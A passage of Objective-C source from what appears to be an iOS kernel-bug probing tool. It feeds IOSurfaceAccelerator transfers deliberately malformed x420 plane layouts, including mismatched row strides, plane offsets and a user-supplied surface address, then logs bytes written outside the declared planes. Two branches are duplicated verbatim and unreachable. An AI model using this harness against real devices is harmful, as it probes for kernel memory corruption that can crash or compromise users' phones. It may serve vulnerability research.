                [KPLog.shared setBreadcrumb:[NSString stringWithFormat:@"iosa:pi:%ld", (long)sDim]];
                NSDictionary *piProps = @{
                    (__bridge NSString *)kIOSurfaceWidth: @(sDim),
                    (__bridge NSString *)kIOSurfaceHeight: @(sDim),
                    (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'x420'),
                    (__bridge NSString *)kIOSurfaceAllocSize: @(sAlloc),
                    (__bridge NSString *)kIOSurfacePlaneInfo: @[
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(sDim), (__bridge NSString *)kIOSurfacePlaneHeight: @(sDim), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(sBpr), (__bridge NSString *)kIOSurfacePlaneOffset: @0, (__bridge NSString *)kIOSurfacePlaneSize: @(sP0) },
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(sDim / 2), (__bridge NSString *)kIOSurfacePlaneHeight: @(sDim / 2), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(sBpr), (__bridge NSString *)kIOSurfacePlaneOffset: @(sP0), (__bridge NSString *)kIOSurfacePlaneSize: @(sP1) }
                    ]
                };
                IOSurfaceRef pSurf = IOSurfaceCreate((__bridge CFDictionaryRef)piProps);
                if (pSurf) {
                    size_t pSz = IOSurfaceGetAllocSize(pSurf);
                    size_t pPl = IOSurfaceGetPlaneCount(pSurf);
                    if (IOSurfaceLock(pSurf, 0, NULL) == KERN_SUCCESS) {
                        void *pb = IOSurfaceGetBaseAddress(pSurf);
                        if (pb && pSz > 0) memset(pb, 0x11, pSz);
                        IOSurfaceUnlock(pSurf, 0, NULL);
                    }
                    kern_return_t pKr = (kern_return_t)0xe00002c7;
                    @try { pKr = fTransfer(accel, liveSurf, pSurf, NULL, NULL, NULL, NULL); }
                    @catch (NSException *ex) { (void)ex; pKr = (kern_return_t)0xe00002bc; }
                    NSMutableArray<NSString *> *runs = [NSMutableArray array];
                    NSMutableString *tailHex = [NSMutableString string];
                    if (IOSurfaceLock(pSurf, kIOSurfaceLockReadOnly, NULL) == KERN_SUCCESS) {
                        const uint8_t *pb = (const uint8_t *)IOSurfaceGetBaseAddress(pSurf);
                        if (pb && pSz > 0) {
                            size_t rStart = SIZE_MAX;
                            for (size_t idx = 0; idx < pSz; idx++) {
                                BOOL mod = (pb[idx] != 0x11);
                                if (mod && rStart == SIZE_MAX) rStart = idx;
                                else if (!mod && rStart != SIZE_MAX) {
                                    if (runs.count < 16) [runs addObject:[NSString stringWithFormat:@"%zu..%zu(%zu)", rStart, idx - 1, idx - rStart]];
                                    rStart = SIZE_MAX;
                                }
                            }
                            if (rStart != SIZE_MAX && runs.count < 16) {
                                [runs addObject:[NSString stringWithFormat:@"%zu..%zu(%zu)", rStart, pSz - 1, pSz - rStart]];
                            }
                            size_t tOff = sP0 + sP1;
                            for (size_t ti = tOff; ti < tOff + 32 && ti < pSz; ti++) {
                                [tailHex appendFormat:@"%02x", pb[ti]];
                            }
                        }
                        IOSurfaceUnlock(pSurf, kIOSurfaceLockReadOnly, NULL);
                    }
                    NSString *pLine = [NSString stringWithFormat:@"  iosa:pi(%ld) sz=%zu pl=%zu kr=0x%x runs=[%@] tail32=%@",
                                       (long)sDim, pSz, pPl, (unsigned)pKr, [runs componentsJoinedByString:@","], tailHex];
                    [KPLog.shared append:pLine];
                    [report appendFormat:@"%@\n", pLine];
                    CFRelease(pSurf);
                }
            }
        } else if (self.mode == KPRebootIsolationModeAutoX420_SplitPlaneInfo) {
            struct { const char *tag; size_t bpr; size_t p0Sz; size_t p1Off; size_t p1Sz; size_t allocSz; } splitCases[2] = {
                { "split128", 128, 16384, 32768, 8192, 65536 },
                { "bpr256",   256, 32768, 32768, 16384, 65536 }
            };
            for (size_t ci = 0; ci < 2; ci++) {
                [KPLog.shared setBreadcrumb:[NSString stringWithFormat:@"iosa:%s", splitCases[ci].tag]];
                NSDictionary *spProps = @{
                    (__bridge NSString *)kIOSurfaceWidth: @128,
                    (__bridge NSString *)kIOSurfaceHeight: @128,
                    (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'x420'),
                    (__bridge NSString *)kIOSurfaceAllocSize: @(splitCases[ci].allocSz),
                    (__bridge NSString *)kIOSurfacePlaneInfo: @[
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @128, (__bridge NSString *)kIOSurfacePlaneHeight: @128, (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(splitCases[ci].bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @0, (__bridge NSString *)kIOSurfacePlaneSize: @(splitCases[ci].p0Sz) },
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @64, (__bridge NSString *)kIOSurfacePlaneHeight: @64, (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(splitCases[ci].bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @(splitCases[ci].p1Off), (__bridge NSString *)kIOSurfacePlaneSize: @(splitCases[ci].p1Sz) }
                    ]
                };
                IOSurfaceRef spSurf = IOSurfaceCreate((__bridge CFDictionaryRef)spProps);
                if (spSurf) {
                    size_t spSz = IOSurfaceGetAllocSize(spSurf);
                    size_t spPl = IOSurfaceGetPlaneCount(spSurf);
                    if (IOSurfaceLock(spSurf, 0, NULL) == KERN_SUCCESS) {
                        void *sb = IOSurfaceGetBaseAddress(spSurf);
                        if (sb && spSz > 0) memset(sb, 0x11, spSz);
                        IOSurfaceUnlock(spSurf, 0, NULL);
                    }
                    kern_return_t spKr = (kern_return_t)0xe00002c7;
                    @try { spKr = fTransfer(accel, liveSurf, spSurf, NULL, NULL, NULL, NULL); }
                    @catch (NSException *ex) { (void)ex; spKr = (kern_return_t)0xe00002bc; }
                    NSMutableArray<NSString *> *runs = [NSMutableArray array];
                    if (IOSurfaceLock(spSurf, kIOSurfaceLockReadOnly, NULL) == KERN_SUCCESS) {
                        const uint8_t *sb = (const uint8_t *)IOSurfaceGetBaseAddress(spSurf);
                        if (sb && spSz > 0) {
                            size_t rStart = SIZE_MAX;
                            for (size_t idx = 0; idx < spSz; idx++) {
                                BOOL mod = (sb[idx] != 0x11);
                                if (mod && rStart == SIZE_MAX) rStart = idx;
                                else if (!mod && rStart != SIZE_MAX) {
                                    if (runs.count < 16) [runs addObject:[NSString stringWithFormat:@"%zu..%zu(%zu)", rStart, idx - 1, idx - rStart]];
                                    rStart = SIZE_MAX;
                                }
                            }
                            if (rStart != SIZE_MAX && runs.count < 16) {
                                [runs addObject:[NSString stringWithFormat:@"%zu..%zu(%zu)", rStart, spSz - 1, spSz - rStart]];
                            }
                        }
                        IOSurfaceUnlock(spSurf, kIOSurfaceLockReadOnly, NULL);
                    }
                    NSString *spLine = [NSString stringWithFormat:@"  iosa:%s sz=%zu pl=%zu kr=0x%x runs=[%@]",
                                        splitCases[ci].tag, spSz, spPl, (unsigned)spKr, [runs componentsJoinedByString:@","]];
                    [KPLog.shared append:spLine];
                    [report appendFormat:@"%@\n", spLine];
                    CFRelease(spSurf);
                }
            }
        } else if (self.mode == KPRebootIsolationModeAutoX420_BprWidthCross) {
            struct { const char *tag; NSInteger w; NSInteger h; size_t bpr; size_t p0Sz; size_t p1Off; size_t p1Sz; size_t allocSz; } xCases[3] = {
                { "w128_bpr192", 128, 128, 192, 24576, 32768, 12288, 131072 },
                { "w192_bpr320", 192, 192, 320, 61440, 65536, 30720, 131072 },
                { "w256_bpr384", 256, 128, 384, 49152, 65536, 24576, 131072 }
            };
            for (size_t ci = 0; ci < 3; ci++) {
                [KPLog.shared setBreadcrumb:[NSString stringWithFormat:@"iosa:%s", xCases[ci].tag]];
                NSDictionary *spProps = @{
                    (__bridge NSString *)kIOSurfaceWidth: @(xCases[ci].w),
                    (__bridge NSString *)kIOSurfaceHeight: @(xCases[ci].h),
                    (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'x420'),
                    (__bridge NSString *)kIOSurfaceAllocSize: @(xCases[ci].allocSz),
                    (__bridge NSString *)kIOSurfacePlaneInfo: @[
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(xCases[ci].w), (__bridge NSString *)kIOSurfacePlaneHeight: @(xCases[ci].h), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(xCases[ci].bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @0, (__bridge NSString *)kIOSurfacePlaneSize: @(xCases[ci].p0Sz) },
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(xCases[ci].w / 2), (__bridge NSString *)kIOSurfacePlaneHeight: @(xCases[ci].h / 2), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(xCases[ci].bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @(xCases[ci].p1Off), (__bridge NSString *)kIOSurfacePlaneSize: @(xCases[ci].p1Sz) }
                    ]
                };
                IOSurfaceRef spSurf = IOSurfaceCreate((__bridge CFDictionaryRef)spProps);
                if (spSurf) {
                    size_t spSz = IOSurfaceGetAllocSize(spSurf);
                    size_t spPl = IOSurfaceGetPlaneCount(spSurf);
                    if (IOSurfaceLock(spSurf, 0, NULL) == KERN_SUCCESS) {
                        void *sb = IOSurfaceGetBaseAddress(spSurf);
                        if (sb && spSz > 0) memset(sb, 0x11, spSz);
                        IOSurfaceUnlock(spSurf, 0, NULL);
                    }
                    kern_return_t spKr = (kern_return_t)0xe00002c7;
                    @try { spKr = fTransfer(accel, liveSurf, spSurf, NULL, NULL, NULL, NULL); }
                    @catch (NSException *ex) { (void)ex; spKr = (kern_return_t)0xe00002bc; }
                    NSArray<NSString *> *runs = @[];
                    NSMutableString *p0Tail = [NSMutableString string];
                    NSMutableString *p1Tail = [NSMutableString string];
                    if (IOSurfaceLock(spSurf, kIOSurfaceLockReadOnly, NULL) == KERN_SUCCESS) {
                        const uint8_t *sb = (const uint8_t *)IOSurfaceGetBaseAddress(spSurf);
                        if (sb && spSz > 0) {
                            runs = [self modifiedRunsInBuffer:sb length:spSz];
                            for (size_t ti = xCases[ci].p0Sz; ti < xCases[ci].p0Sz + 16 && ti < spSz; ti++) {
                                [p0Tail appendFormat:@"%02x", sb[ti]];
                            }
                            size_t p1End = xCases[ci].p1Off + xCases[ci].p1Sz;
                            for (size_t ti = p1End; ti < p1End + 16 && ti < spSz; ti++) {
                                [p1Tail appendFormat:@"%02x", sb[ti]];
                            }
                        }
                        IOSurfaceUnlock(spSurf, kIOSurfaceLockReadOnly, NULL);
                    }
                    NSString *spLine = [NSString stringWithFormat:@"  iosa:%s sz=%zu pl=%zu kr=0x%x runs=[%@] p0Tail=%@ p1Tail=%@",
                                        xCases[ci].tag, spSz, spPl, (unsigned)spKr,
                                        [runs componentsJoinedByString:@","], p0Tail, p1Tail];
                    [KPLog.shared append:spLine];
                    [report appendFormat:@"%@\n", spLine];
                    CFRelease(spSurf);
                }
            }
        } else if (self.mode == KPRebootIsolationModeAutoX420_PageBprSweep) {
            struct { const char *tag; NSInteger surfW; NSInteger p0W; NSInteger h; size_t bpr; size_t p0Sz; size_t p1Off; size_t p1Sz; size_t allocSz; } pCases[3] = {
                { "w128_bpr64",      128, 128, 128,  64,  8192, 32768,  4096, 131072 },
                { "p0_page_edge",    128, 128, 128, 128, 16384, 32768,  8192,  65536 },
                { "w128_pw256_mism", 128, 256, 128, 256, 32768, 65536, 16384, 131072 }
            };
            for (size_t ci = 0; ci < 3; ci++) {
                [KPLog.shared setBreadcrumb:[NSString stringWithFormat:@"iosa:%s", pCases[ci].tag]];
                NSDictionary *spProps = @{
                    (__bridge NSString *)kIOSurfaceWidth: @(pCases[ci].surfW),
                    (__bridge NSString *)kIOSurfaceHeight: @(pCases[ci].h),
                    (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'x420'),
                    (__bridge NSString *)kIOSurfaceAllocSize: @(pCases[ci].allocSz),
                    (__bridge NSString *)kIOSurfacePlaneInfo: @[
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(pCases[ci].p0W), (__bridge NSString *)kIOSurfacePlaneHeight: @(pCases[ci].h), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(pCases[ci].bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @0, (__bridge NSString *)kIOSurfacePlaneSize: @(pCases[ci].p0Sz) },
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(pCases[ci].p0W / 2), (__bridge NSString *)kIOSurfacePlaneHeight: @(pCases[ci].h / 2), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(pCases[ci].bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @(pCases[ci].p1Off), (__bridge NSString *)kIOSurfacePlaneSize: @(pCases[ci].p1Sz) }
                    ]
                };
                IOSurfaceRef spSurf = IOSurfaceCreate((__bridge CFDictionaryRef)spProps);
                if (spSurf) {
                    size_t spSz = IOSurfaceGetAllocSize(spSurf);
                    size_t spPl = IOSurfaceGetPlaneCount(spSurf);
                    if (IOSurfaceLock(spSurf, 0, NULL) == KERN_SUCCESS) {
                        void *sb = IOSurfaceGetBaseAddress(spSurf);
                        if (sb && spSz > 0) memset(sb, 0x11, spSz);
                        IOSurfaceUnlock(spSurf, 0, NULL);
                    }
                    kern_return_t spKr = (kern_return_t)0xe00002c7;
                    @try { spKr = fTransfer(accel, liveSurf, spSurf, NULL, NULL, NULL, NULL); }
                    @catch (NSException *ex) { (void)ex; spKr = (kern_return_t)0xe00002bc; }
                    NSArray<NSString *> *runs = @[];
                    NSMutableString *p0Tail = [NSMutableString string];
                    NSMutableString *p1Tail = [NSMutableString string];
                    if (IOSurfaceLock(spSurf, kIOSurfaceLockReadOnly, NULL) == KERN_SUCCESS) {
                        const uint8_t *sb = (const uint8_t *)IOSurfaceGetBaseAddress(spSurf);
                        if (sb && spSz > 0) {
                            runs = [self modifiedRunsInBuffer:sb length:spSz];
                            for (size_t ti = pCases[ci].p0Sz; ti < pCases[ci].p0Sz + 16 && ti < spSz; ti++) {
                                [p0Tail appendFormat:@"%02x", sb[ti]];
                            }
                            size_t p1End = pCases[ci].p1Off + pCases[ci].p1Sz;
                            for (size_t ti = p1End; ti < p1End + 16 && ti < spSz; ti++) {
                                [p1Tail appendFormat:@"%02x", sb[ti]];
                            }
                        }
                        IOSurfaceUnlock(spSurf, kIOSurfaceLockReadOnly, NULL);
                    }
                    NSString *spLine = [NSString stringWithFormat:@"  iosa:%s sz=%zu pl=%zu kr=0x%x runs=[%@] p0Tail=%@ p1Tail=%@",
                                        pCases[ci].tag, spSz, spPl, (unsigned)spKr,
                                        [runs componentsJoinedByString:@","], p0Tail, p1Tail];
                    [KPLog.shared append:spLine];
                    [report appendFormat:@"%@\n", spLine];
                    CFRelease(spSurf);
                }
            }
        } else if (self.mode == KPRebootIsolationModeAutoX420_Split192AndBpr) {
            struct { const char *tag; NSInteger dim; size_t bpr; size_t p0Sz; size_t p1Off; size_t p1Sz; size_t allocSz; } s192Cases[3] = {
                { "split192",     192, 256, 49152, 65536, 24576, 131072 },
                { "w160_bpr256",  160, 256, 40960, 65536, 20480, 131072 },
                { "split_bpr256", 128, 256, 32768, 65536, 16384, 131072 }
            };
            for (size_t ci = 0; ci < 3; ci++) {
                [KPLog.shared setBreadcrumb:[NSString stringWithFormat:@"iosa:%s", s192Cases[ci].tag]];
                NSInteger sDim = s192Cases[ci].dim;
                NSDictionary *spProps = @{
                    (__bridge NSString *)kIOSurfaceWidth: @(sDim),
                    (__bridge NSString *)kIOSurfaceHeight: @(sDim),
                    (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'x420'),
                    (__bridge NSString *)kIOSurfaceAllocSize: @(s192Cases[ci].allocSz),
                    (__bridge NSString *)kIOSurfacePlaneInfo: @[
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(sDim), (__bridge NSString *)kIOSurfacePlaneHeight: @(sDim), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(s192Cases[ci].bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @0, (__bridge NSString *)kIOSurfacePlaneSize: @(s192Cases[ci].p0Sz) },
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(sDim / 2), (__bridge NSString *)kIOSurfacePlaneHeight: @(sDim / 2), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(s192Cases[ci].bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @(s192Cases[ci].p1Off), (__bridge NSString *)kIOSurfacePlaneSize: @(s192Cases[ci].p1Sz) }
                    ]
                };
                IOSurfaceRef spSurf = IOSurfaceCreate((__bridge CFDictionaryRef)spProps);
                if (spSurf) {
                    size_t spSz = IOSurfaceGetAllocSize(spSurf);
                    size_t spPl = IOSurfaceGetPlaneCount(spSurf);
                    if (IOSurfaceLock(spSurf, 0, NULL) == KERN_SUCCESS) {
                        void *sb = IOSurfaceGetBaseAddress(spSurf);
                        if (sb && spSz > 0) memset(sb, 0x11, spSz);
                        IOSurfaceUnlock(spSurf, 0, NULL);
                    }
                    kern_return_t spKr = (kern_return_t)0xe00002c7;
                    @try { spKr = fTransfer(accel, liveSurf, spSurf, NULL, NULL, NULL, NULL); }
                    @catch (NSException *ex) { (void)ex; spKr = (kern_return_t)0xe00002bc; }
                    NSArray<NSString *> *runs = @[];
                    NSMutableString *p0Tail = [NSMutableString string];
                    NSMutableString *p1Tail = [NSMutableString string];
                    if (IOSurfaceLock(spSurf, kIOSurfaceLockReadOnly, NULL) == KERN_SUCCESS) {
                        const uint8_t *sb = (const uint8_t *)IOSurfaceGetBaseAddress(spSurf);
                        if (sb && spSz > 0) {
                            runs = [self modifiedRunsInBuffer:sb length:spSz];
                            for (size_t ti = s192Cases[ci].p0Sz; ti < s192Cases[ci].p0Sz + 16 && ti < spSz; ti++) {
                                [p0Tail appendFormat:@"%02x", sb[ti]];
                            }
                            size_t p1End = s192Cases[ci].p1Off + s192Cases[ci].p1Sz;
                            for (size_t ti = p1End; ti < p1End + 16 && ti < spSz; ti++) {
                                [p1Tail appendFormat:@"%02x", sb[ti]];
                            }
                        }
                        IOSurfaceUnlock(spSurf, kIOSurfaceLockReadOnly, NULL);
                    }
                    NSString *spLine = [NSString stringWithFormat:@"  iosa:%s sz=%zu pl=%zu kr=0x%x runs=[%@] p0Tail=%@ p1Tail=%@",
                                        s192Cases[ci].tag, spSz, spPl, (unsigned)spKr,
                                        [runs componentsJoinedByString:@","], p0Tail, p1Tail];
                    [KPLog.shared append:spLine];
                    [report appendFormat:@"%@\n", spLine];
                    CFRelease(spSurf);
                }
            }
        } else if (self.mode == KPRebootIsolationModeAutoX420_BprWidthCross) {
            struct { const char *tag; NSInteger w; NSInteger h; size_t bpr; size_t p0Sz; size_t p1Off; size_t p1Sz; size_t allocSz; } xCases[3] = {
                { "w128_bpr192", 128, 128, 192, 24576, 32768, 12288, 131072 },
                { "w192_bpr320", 192, 192, 320, 61440, 65536, 30720, 131072 },
                { "w256_bpr384", 256, 128, 384, 49152, 65536, 24576, 131072 }
            };
            for (size_t ci = 0; ci < 3; ci++) {
                [KPLog.shared setBreadcrumb:[NSString stringWithFormat:@"iosa:%s", xCases[ci].tag]];
                NSDictionary *spProps = @{
                    (__bridge NSString *)kIOSurfaceWidth: @(xCases[ci].w),
                    (__bridge NSString *)kIOSurfaceHeight: @(xCases[ci].h),
                    (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'x420'),
                    (__bridge NSString *)kIOSurfaceAllocSize: @(xCases[ci].allocSz),
                    (__bridge NSString *)kIOSurfacePlaneInfo: @[
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(xCases[ci].w), (__bridge NSString *)kIOSurfacePlaneHeight: @(xCases[ci].h), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(xCases[ci].bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @0, (__bridge NSString *)kIOSurfacePlaneSize: @(xCases[ci].p0Sz) },
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(xCases[ci].w / 2), (__bridge NSString *)kIOSurfacePlaneHeight: @(xCases[ci].h / 2), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(xCases[ci].bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @(xCases[ci].p1Off), (__bridge NSString *)kIOSurfacePlaneSize: @(xCases[ci].p1Sz) }
                    ]
                };
                IOSurfaceRef spSurf = IOSurfaceCreate((__bridge CFDictionaryRef)spProps);
                if (spSurf) {
                    size_t spSz = IOSurfaceGetAllocSize(spSurf);
                    size_t spPl = IOSurfaceGetPlaneCount(spSurf);
                    if (IOSurfaceLock(spSurf, 0, NULL) == KERN_SUCCESS) {
                        void *sb = IOSurfaceGetBaseAddress(spSurf);
                        if (sb && spSz > 0) memset(sb, 0x11, spSz);
                        IOSurfaceUnlock(spSurf, 0, NULL);
                    }
                    kern_return_t spKr = (kern_return_t)0xe00002c7;
                    @try { spKr = fTransfer(accel, liveSurf, spSurf, NULL, NULL, NULL, NULL); }
                    @catch (NSException *ex) { (void)ex; spKr = (kern_return_t)0xe00002bc; }
                    NSArray<NSString *> *runs = @[];
                    NSMutableString *p0Tail = [NSMutableString string];
                    NSMutableString *p1Tail = [NSMutableString string];
                    if (IOSurfaceLock(spSurf, kIOSurfaceLockReadOnly, NULL) == KERN_SUCCESS) {
                        const uint8_t *sb = (const uint8_t *)IOSurfaceGetBaseAddress(spSurf);
                        if (sb && spSz > 0) {
                            runs = [self modifiedRunsInBuffer:sb length:spSz];
                            for (size_t ti = xCases[ci].p0Sz; ti < xCases[ci].p0Sz + 16 && ti < spSz; ti++) {
                                [p0Tail appendFormat:@"%02x", sb[ti]];
                            }
                            size_t p1End = xCases[ci].p1Off + xCases[ci].p1Sz;
                            for (size_t ti = p1End; ti < p1End + 16 && ti < spSz; ti++) {
                                [p1Tail appendFormat:@"%02x", sb[ti]];
                            }
                        }
                        IOSurfaceUnlock(spSurf, kIOSurfaceLockReadOnly, NULL);
                    }
                    NSString *spLine = [NSString stringWithFormat:@"  iosa:%s sz=%zu pl=%zu kr=0x%x runs=[%@] p0Tail=%@ p1Tail=%@",
                                        xCases[ci].tag, spSz, spPl, (unsigned)spKr,
                                        [runs componentsJoinedByString:@","], p0Tail, p1Tail];
                    [KPLog.shared append:spLine];
                    [report appendFormat:@"%@\n", spLine];
                    CFRelease(spSurf);
                }
            }
        } else if (self.mode == KPRebootIsolationModeAutoX420_PageBprSweep) {
            struct { const char *tag; NSInteger surfW; NSInteger p0W; NSInteger h; size_t bpr; size_t p0Sz; size_t p1Off; size_t p1Sz; size_t allocSz; } pCases[3] = {
                { "w128_bpr64",      128, 128, 128,  64,  8192, 32768,  4096, 131072 },
                { "p0_page_edge",    128, 128, 128, 128, 16384, 32768,  8192,  65536 },
                { "w128_pw256_mism", 128, 256, 128, 256, 32768, 65536, 16384, 131072 }
            };
            for (size_t ci = 0; ci < 3; ci++) {
                [KPLog.shared setBreadcrumb:[NSString stringWithFormat:@"iosa:%s", pCases[ci].tag]];
                NSDictionary *spProps = @{
                    (__bridge NSString *)kIOSurfaceWidth: @(pCases[ci].surfW),
                    (__bridge NSString *)kIOSurfaceHeight: @(pCases[ci].h),
                    (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'x420'),
                    (__bridge NSString *)kIOSurfaceAllocSize: @(pCases[ci].allocSz),
                    (__bridge NSString *)kIOSurfacePlaneInfo: @[
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(pCases[ci].p0W), (__bridge NSString *)kIOSurfacePlaneHeight: @(pCases[ci].h), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(pCases[ci].bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @0, (__bridge NSString *)kIOSurfacePlaneSize: @(pCases[ci].p0Sz) },
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(pCases[ci].p0W / 2), (__bridge NSString *)kIOSurfacePlaneHeight: @(pCases[ci].h / 2), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(pCases[ci].bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @(pCases[ci].p1Off), (__bridge NSString *)kIOSurfacePlaneSize: @(pCases[ci].p1Sz) }
                    ]
                };
                IOSurfaceRef spSurf = IOSurfaceCreate((__bridge CFDictionaryRef)spProps);
                if (spSurf) {
                    size_t spSz = IOSurfaceGetAllocSize(spSurf);
                    size_t spPl = IOSurfaceGetPlaneCount(spSurf);
                    if (IOSurfaceLock(spSurf, 0, NULL) == KERN_SUCCESS) {
                        void *sb = IOSurfaceGetBaseAddress(spSurf);
                        if (sb && spSz > 0) memset(sb, 0x11, spSz);
                        IOSurfaceUnlock(spSurf, 0, NULL);
                    }
                    kern_return_t spKr = (kern_return_t)0xe00002c7;
                    @try { spKr = fTransfer(accel, liveSurf, spSurf, NULL, NULL, NULL, NULL); }
                    @catch (NSException *ex) { (void)ex; spKr = (kern_return_t)0xe00002bc; }
                    NSArray<NSString *> *runs = @[];
                    NSMutableString *p0Tail = [NSMutableString string];
                    NSMutableString *p1Tail = [NSMutableString string];
                    if (IOSurfaceLock(spSurf, kIOSurfaceLockReadOnly, NULL) == KERN_SUCCESS) {
                        const uint8_t *sb = (const uint8_t *)IOSurfaceGetBaseAddress(spSurf);
                        if (sb && spSz > 0) {
                            runs = [self modifiedRunsInBuffer:sb length:spSz];
                            for (size_t ti = pCases[ci].p0Sz; ti < pCases[ci].p0Sz + 16 && ti < spSz; ti++) {
                                [p0Tail appendFormat:@"%02x", sb[ti]];
                            }
                            size_t p1End = pCases[ci].p1Off + pCases[ci].p1Sz;
                            for (size_t ti = p1End; ti < p1End + 16 && ti < spSz; ti++) {
                                [p1Tail appendFormat:@"%02x", sb[ti]];
                            }
                        }
                        IOSurfaceUnlock(spSurf, kIOSurfaceLockReadOnly, NULL);
                    }
                    NSString *spLine = [NSString stringWithFormat:@"  iosa:%s sz=%zu pl=%zu kr=0x%x runs=[%@] p0Tail=%@ p1Tail=%@",
                                        pCases[ci].tag, spSz, spPl, (unsigned)spKr,
                                        [runs componentsJoinedByString:@","], p0Tail, p1Tail];
                    [KPLog.shared append:spLine];
                    [report appendFormat:@"%@\n", spLine];
                    CFRelease(spSurf);
                }
            }
        } else if (self.mode == KPRebootIsolationModeAutoX420_SurfPlaneBounds) {
            CFStringRef *srPtr = (CFStringRef *)dlsym(isaFw, "kIOSurfaceAcceleratorSourceRect");
            CFStringRef *drPtr = (CFStringRef *)dlsym(isaFw, "kIOSurfaceAcceleratorDestRect");
            NSString *srK = (srPtr && *srPtr) ? (__bridge NSString *)(*srPtr) : @"SourceRect";
            NSString *drK = (drPtr && *drPtr) ? (__bridge NSString *)(*drPtr) : @"DestRect";
            NSDictionary *sub64Opts = @{
                srK: @{ @"X": @0, @"Y": @0, @"Width": @64, @"Height": @64 },
                drK: @{ @"X": @0, @"Y": @0, @"Width": @64, @"Height": @64 }
            };
            struct {
                const char *tag;
                NSInteger surfW;
                NSInteger surfH;
                NSInteger p0W;
                NSInteger p0H;
                size_t bpr;
                size_t p0Sz;
                size_t p1Off;
                size_t p1Sz;
                size_t allocSz;
                BOOL useSubRect;
                BOOL useUserPtr;
            } spCases[4] = {
                { "w256_pw128_bpr256", 256, 128, 128, 128, 256, 32768, 65536, 16384, 131072, NO,  NO },
                { "w128_h256_ph128",   128, 256, 128, 128, 256, 32768, 81920, 16384, 131072, NO,  NO },
                { "w128_bpr128_rect64",128, 128, 128, 128, 128, 16384, 32768,  8192,  65536, YES, NO },
                { "uptr_w128_bpr128",  128, 128, 128, 128, 128, 16384, 32768,  8192, 131072, NO,  YES }
            };
            for (size_t ci = 0; ci < 4; ci++) {
                [KPLog.shared setBreadcrumb:[NSString stringWithFormat:@"iosa:%s", spCases[ci].tag]];
                vm_address_t uPtr = 0;
                if (spCases[ci].useUserPtr) {
                    if (vm_allocate(mach_task_self(), &uPtr, spCases[ci].allocSz, VM_FLAGS_ANYWHERE) != KERN_SUCCESS) {
                        uPtr = 0;
                    } else {
                        memset((void *)uPtr, 0x11, spCases[ci].allocSz);
                    }
                }
                NSMutableDictionary *spProps = [@{
                    (__bridge NSString *)kIOSurfaceWidth: @(spCases[ci].surfW),
                    (__bridge NSString *)kIOSurfaceHeight: @(spCases[ci].surfH),
                    (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'x420'),
                    (__bridge NSString *)kIOSurfaceAllocSize: @(spCases[ci].allocSz),
                    (__bridge NSString *)kIOSurfacePlaneInfo: @[
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(spCases[ci].p0W), (__bridge NSString *)kIOSurfacePlaneHeight: @(spCases[ci].p0H), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(spCases[ci].bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @0, (__bridge NSString *)kIOSurfacePlaneSize: @(spCases[ci].p0Sz) },
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(spCases[ci].p0W / 2), (__bridge NSString *)kIOSurfacePlaneHeight: @(spCases[ci].p0H / 2), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(spCases[ci].bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @(spCases[ci].p1Off), (__bridge NSString *)kIOSurfacePlaneSize: @(spCases[ci].p1Sz) }
                    ]
                } mutableCopy];
                if (uPtr) {
                    spProps[@"IOSurfaceAddress"] = @((uint64_t)uPtr);
                }
                IOSurfaceRef spSurf = IOSurfaceCreate((__bridge CFDictionaryRef)spProps);
                if (spSurf) {
                    size_t spSz = IOSurfaceGetAllocSize(spSurf);
                    size_t spPl = IOSurfaceGetPlaneCount(spSurf);
                    if (IOSurfaceLock(spSurf, 0, NULL) == KERN_SUCCESS) {
                        void *sb = IOSurfaceGetBaseAddress(spSurf);
                        if (sb && spSz > 0) memset(sb, 0x11, spSz);
